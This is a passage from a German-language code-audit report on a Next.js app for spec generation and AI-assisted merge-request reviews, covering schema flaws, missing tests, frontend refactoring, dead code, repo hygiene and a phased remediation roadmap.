- `CodeReview` und `MrHandback` haben **keine `workspace`-Spalte**, obwohl Settings und Tokens pro Workspace gelten. `latestHandbacks()` liest die Handbacks aller Workspaces und lädt deren Details mit dem Token des aktuellen Workspace. Ein Review, das unter „sihu“ gestartet und unter „dev“ veröffentlicht wird, läuft über das falsche Konto. Abhilfe: Spalte ergänzen (Backfill `'dev'`) und überall danach filtern.
- Workspaces sind im Code hart verdrahtet (`["dev", "sihu"]`). Die Settings-ID ist `index + 1`, eine Umsortierung im Array vertauscht also die Settings. Der Kommentar in `workspaces.ts` („Connections … are global“) widerspricht dem tatsächlichen Verhalten (Settings pro Workspace). Mittelfristig sollte `Workspace` eine eigene Tabelle sein, mit `Settings.workspaceId` als FK.
- **Denormalisierung:** `SpecChange` und `ChangeRepo` führen dieselben Felder doppelt (`repository`/`fullName`, `branch`, `validationJson`, `valid`, `publishedCommitSha`, …). Die Angaben auf `SpecChange` sind ein Überbleibsel aus der Zeit vor Multi-Repo. Sie sollten aus `ChangeRepo` abgeleitet werden.
- Status und Typen sind Strings ohne Enum oder CHECK. `previousReviewId` und `lastRunId` haben keine FK. `MrHandback` hat keinen Unique-Key (doppelte Zeilen sind harmlos, aber unnötig). Der Index `SpecChange @@index([repository, issueKey])` wird vermutlich nicht genutzt.
- JSON wird in String-Spalten gespeichert (`*Json`). Für SQLite ist das in Ordnung, aber `JSON.parse` ist nicht überall abgesichert (`getChangeView`). Abhilfe: zentrale `parseJson(schema, value)`-Helfer mit zod.

### Q3 Tests
Es gibt **keine Tests** und kein Test-Script. Dabei ist viel Logik pur und gut testbar:
- `checkReviewCommand` (Sicherheitsgrenze!)
- `parsePatch`/`locateLine`
- `computeAuthorStatus`
- `parseTasks`
- `issueKeysIn`
- `jiraWikiToMarkdown`
- `statusRank`
- `normalizeRepoPath`
- `normalizeArtifactPath`
- die Stage-Ableitung im Overview

**Empfehlung:**
1. **Vitest** mit Unit-Tests für die genannten Funktionen. Für die Review-Policy zusätzlich eine Liste von Angriffs-Kommandos als Regressionstest.
2. **Integrationstests** gegen `scripts/mock-services.mjs` für Generate → Publish → MR und Review → Publish.
3. **CI** (GitHub Actions oder GitLab CI) mit `typecheck`, `lint`, `test`, `prisma migrate diff` und `docker build`.

### Q4 Frontend-Struktur
- **Monolithische Client-Komponenten:**
  - `ticket-details.tsx` (rund 890 Zeilen): einen `useTicketSpec(project, key)`-Hook herausziehen (SWR, Actions, SSE). Die Panels `NoSpecs`, `Draft`, `Published`, `Error`, `RunHistory` werden eigene Dateien.
  - `mr-details.tsx` (rund 700 Zeilen): ein `useMergeRequest()`-Hook mit einer gebündelten `reload()`-Funktion (heute sind es vier einzelne `mutate`). `Decision`, `AuthorStatus` und `ReviewPanel` kommen in eigene Dateien.
  - `settings-form.tsx` (rund 710 Zeilen): eine Komponente pro Abschnitt. Die fünf kopierten `testX`-Funktionen werden zu einem `useConnectionTest()`.
- **Duplikate:**
  - Checkout-Flow (`implement-panel.tsx:113` und `local-branch.tsx:44`)
  - Merge-Flow, dreimal vorhanden
  - fünf Clipboard-Helfer, zwei davon ohne try/catch
  - `Section`/`Field` doppelt
  - `timeAgo` liegt in `reviews/`, wird aber überall genutzt

  Abhilfe: `useCheckout`, `useMergeAction`, `copyToClipboard` und `lib/client/format.ts`.
- **Verbindungs-Last:**
  - SSE bleibt offen, auch wenn kein Run läuft (`ticket-details.tsx:105`, `mr-details.tsx:459`), obwohl der Server `replay_end.active` mitliefert.
  - Dazu kommt Polling im Takt von 2,5 bis 10 Sekunden.
  - Mit mehreren Tabs ist das HTTP/1.1-Limit von 6 Verbindungen pro Origin schnell erreicht, und Requests hängen.

  Abhilfe: SSE nur öffnen, solange ein Run aktiv ist, und das Polling pausieren, solange SSE verbunden ist.
- **`use-run-events.ts`:**
  - Ein `done` während des Replays löst kein `onDone` aus.
  - Die Events werden beim Wechsel der URL nicht zurückgesetzt (das funktioniert nur, weil die Komponenten per `key` neu gemountet werden).
  - `connected` wird nie genutzt.
  - `ClientRunEvent` ist eine Handkopie von `RunEvent`. Besser die Event-Typen in ein gemeinsames Modul ohne `server-only` legen.
- **Kleinere UX-Bugs:**
  - Nach `createMr` bleibt der Button bis zu 10 Sekunden sichtbar und lässt sich doppelt klicken (kein `mutate` auf `implement/local`).
  - In `review-diff.tsx:305` schließt „Save“ den Editor, bevor PATCH fertig ist. Scheitert der Request, ist der Text verloren.
  - `scrollIntoView` in `agent-activity.tsx:141` scrollt die ganze Seite.
  - Wenn `/api/settings` fehlschlägt, zeigt das Settings-Formular endlos einen Skeleton.
  - „Open in workspace“ (`projects-manager.tsx:502`) hat keine Wirkung, weil `PipelineBoard` den URL-Parameter ignoriert.
  - Repo-Zeilen nutzen den Array-Index als `key`.
- **Workspace in SWR-Keys:** mal mit `?workspace=` im Key, mal über eine globale Modulvariable, die **während des Renderns** gesetzt wird (`workspace-provider.tsx:22`). Abhilfe: ein `useWorkspaceSWR`, das den Workspace immer in den Key aufnimmt.
- **Server Components** werden kaum genutzt. Jede Seite lädt alles im Client nacheinander (Projekte, dann Tickets, dann Ticket, dann Spec). Projekte und Settings könnten serverseitig vorgeladen und als SWR-`fallback` übergeben werden.
- **Barrierefreiheit:** Es fehlen `htmlFor`/`id` an Labels, `aria-expanded`, `aria-pressed`, `aria-current`, `aria-live` am Aktivitätslog und ein Label am Copy-Icon-Button. Destruktive Aktionen nutzen `window.confirm`; besser wäre ein AlertDialog.

### Q5 Toter Code (Reste der Implementierungsstufe)
Die Implement-Runtime wurde gelöscht, ihr Unterbau ist aber noch da:
- **`src/lib/impl/**`:** `runCommand`, `resolveCommands`, `createPolicyHook`, `prepareImplRepo`, `pushWorkspace` und `diffFiles` werden nirgends mehr aufgerufen. Das Review hängt nur noch an `SECRET_ENV_VARS`, `allowAll`, `git` und `workspacesDir` sowie an `getImplementationConfig().sandbox`.
- **Spalten:** `SpecChange.implStatus`/`implError` und `ChangeRepo.checksJson`/`baselineJson`/`tasksJson`/`diffJson`/`remoteHeadSha`/`pushedAt` werden nicht mehr genutzt. `ProjectRepository.setupCommand`/`checkCommands` werden in der UI weiter erfasst, aber nie ausgeführt.
- **Settings:** `impl*` (Max Turns, Budget, Auto-Push, Review-Pass, Domains) erscheinen noch im Formular, wirken aber großteils nicht mehr. Das verwirrt Nutzer.
- **Konstante:** `"IMPLEMENT"` steht noch in `agent/events.ts` und `use-run-events.ts`.

**Empfehlung:** Gemeinsame Teile nach `src/lib/git/` bzw. `src/lib/agent/sandbox.ts` verschieben, den Rest löschen, die nicht mehr genutzten Spalten per Migration entfernen und die Settings-UI bereinigen. Das „Sandbox“-Flag gehört dann zu den Review-Einstellungen.

### Abstraktionslecks
- **Engine-Abstraktion:** Reviews umgehen sie und rufen `openClaudeSession` direkt auf (`review/runtime.ts:12,224`). Wer die pi-Engine nutzt, kann keine Reviews machen. Außerdem duplizieren die Review-Optionen `baseOptions`. Entweder die Abstraktion auf Built-in-Tools und Hooks erweitern, oder bewusst dokumentieren, dass Reviews nur mit Claude laufen.
- **SCM-Abstraktion:** Diese Unterschiede zwischen den Providern stehen außerhalb der Provider:
  - die Erkennung von „outdated“ (`review/service.ts:365`)
  - die Syntax für Suggestions (`publish.ts:24`)
  - die Clone-URL (`local/repos.ts:258`)
  - eigene Regexe für Repo-Pfade (`projects.ts:94`)

  Die gehören als Methoden ins `ScmProvider`-Interface: `isOutdated`, `formatSuggestion`, `cloneUrl`, `validatePath`.
- **GitHub-Ergebnisse unvollständig:** `getTree` ignoriert `truncated`. `listMergeRequests` liest nur die ersten 100 Suchtreffer. `treeUrl` encodiert `#` und `?` nicht.

### Q6 Repo-Hygiene
- Die Historie hat nur **4 Commits**. Die Arbeitskopie enthält rund **2.100 geänderte** und rund **8.400 neue** Zeilen, darunter 9 Migrationen und ganze Features (Reviews, Workspaces, Jira-Sync, Overview). Ein Festplattenschaden oder ein versehentliches `git checkout .` vernichtet Wochen an Arbeit. Ein Review oder Rollback einzelner Features ist so auch nicht möglich.
- In `data/` liegen manuelle DB-Backups (`spechub.db.bak-before-*`). Die gehören nicht ins Projektverzeichnis. Sinnvoller ist ein Backup-Script bzw. ein Volume-Snapshot vor `migrate deploy`.
- `AGENTS.md` mischt den von Next generierten Block mit eigenen Regeln. Für die Projektregeln fehlt ein `CLAUDE.md` bzw. ein Kapitel „Architektur“ in der README.

**Empfehlung:** Den aktuellen Stand jetzt in mehrere thematische Commits aufteilen (Reviews, Workspaces, Jira-Sync, Overview, Entfernen der Implement-Stufe) und danach mit Feature-Branches und kleinen Commits weiterarbeiten.

### Kleinigkeiten
- `ConfigError` gibt 412 zurück (das ist für Conditional Requests gedacht); 409 oder 424 passt besser.
- `deleteReview` macht aus jedem DB-Fehler einen 404.
- Die SSE-404 kommen als Text statt JSON.
- `"use client"` in reinen Modulen (`api.ts`, `stage-meta.ts`) hat keine Wirkung.
- Jira: 429 wird nicht auf `RateLimitError` abgebildet. Der Status-Sync zieht einen manuell geschlossenen Ticket (Done) zurück auf „Review“, sobald später ein PR aufgeht. Ein automatisches Zurückbewegen aus „Done“ sollte es nicht geben.
- `review/tools.ts:225`: Die Skill-Regel „Rating ≤ 6, solange ein Blocker offen ist“ wird nicht erzwungen.
- GitLab `getRepo` ruft bei jedem Aufruf erneut `whoami` auf. Die Identität sollte pro Workspace gecacht werden.
- `@types/node` steht auf `^20`, `engines` und das Docker-Image auf Node 22. Besser angleichen.

---

## 8. Empfohlene Roadmap

### Phase 1 – Sicherheit (sofort, ca. 1–2 Tage)
1. **`src/proxy.ts`:** Allowlist für `Host`, Origin- bzw. `Sec-Fetch-Site`-Prüfung bei schreibenden Requests, `Content-Type: application/json` erzwingen (S3, entschärft auch C3).
2. **Kein gespeichertes Token für eine fremde URL:** gilt für die Test- und Lookup-Routen und für URL-Änderungen in `PUT /settings` (S2).
3. **Review-Bash:** entweder durch feste git-MCP-Tools ersetzen oder bubblewrap verpflichtend machen (fail closed). Dazu Env per Allowlist und `.git` read-only (S1, S4).
4. **Symlinks** in Spec-Snapshots und Sandboxes entschärfen (S5).
5. **`headSha` für merge und approve verpflichtend**; Fork-PRs von lokalen Aktionen ausschließen (S6, S7).
6. **Stand committen** und sinnvoll aufteilen (Q6).

### Phase 2 – Korrektheit & Robustheit (ca. 1 Woche)
1. Run-Slot vor dem ersten `await` reservieren und Statusübergänge per Compare-and-Set schreiben (C2). Publish atomar beanspruchen, Lock pro MR (C1).
2. Jira-Sync aus den GET-Pfaden entfernen (C3).
3. Transaktionen für mehrstufige Writes. Prisma-Fehler auf 404/409 abbilden.
4. Timeouts für Octokit, git, tar und Agent-Sessions, dazu `maxBudgetUsd`. Cancel schon in der Vorbereitungsphase (R1).
5. Snapshots mit Leases bzw. Referenzzählung, `mkdtemp` für Sandboxes (R2). Mutex pro lokalem Clone, `GIT_OPTIONAL_LOCKS=0` (C5).
6. Gemeinsamer `ttlCache` mit LRU, Eviction in der RunRegistry (R3). ripgrep statt `RegExp` im Main-Thread (R4).
7. `workspace`-Spalte für `CodeReview` und `MrHandback` (Q2).

### Phase 3 – Wartbarkeit (laufend)
1. Vitest plus Unit-Tests der puren Funktionen, Policy-Regressionstests, Integrationstests gegen das Mock-Script, CI-Pipeline (Q3).
2. zod an der API-Grenze; Settings aus einem deklarativen Schema ableiten (Q1).
3. `lib/impl` auflösen, nicht genutzte Spalten und Settings entfernen (Q5).
4. Große Komponenten in Hooks und Panels zerlegen, gemeinsame Hooks für Checkout, Merge und Connection-Test, `useWorkspaceSWR`; SSE nur bei aktivem Run (Q4).
5. Provider-spezifische Logik in das `ScmProvider`-Interface verschieben.
6. Overview: Stage pro Ticket gezielt berechnen statt das ganze Board zu bauen; erledigte Changes archivieren.
7. README-Kapitel „Architektur & Entscheidungen“ (Single-Process, In-Memory-Registry, Sicherheitsmodell).

---

## 9. Anhang: Kennzahlen

| Kennzahl | Wert |
|---|---|
| Quellcode (ohne `src/generated`) | rund 20.000 Zeilen TS/TSX |
| Route-Handler | 50 (36 schreibende Methoden) |
| Prisma-Modelle / Migrationen | 11 / 17 |
| `tsc --noEmit` | ✅ 0 Fehler |
| `eslint` | ✅ 0 Befunde |
| `@ts-ignore` / `any` / `eslint-disable` | keine gefunden |
| Tests | ❌ keine |
| Commits | 4 (rund 10.500 Zeilen nicht committet) |
| Laufzeitdaten in `data/` | `repos` 405 MB, `workspaces` 313 MB |
| Größte Dateien | `review/service.ts` 793 · `ticket-details.tsx` rund 890 · `settings-form.tsx` 710 · `mr-details.tsx` 704 · `overview/service.ts` 627 |
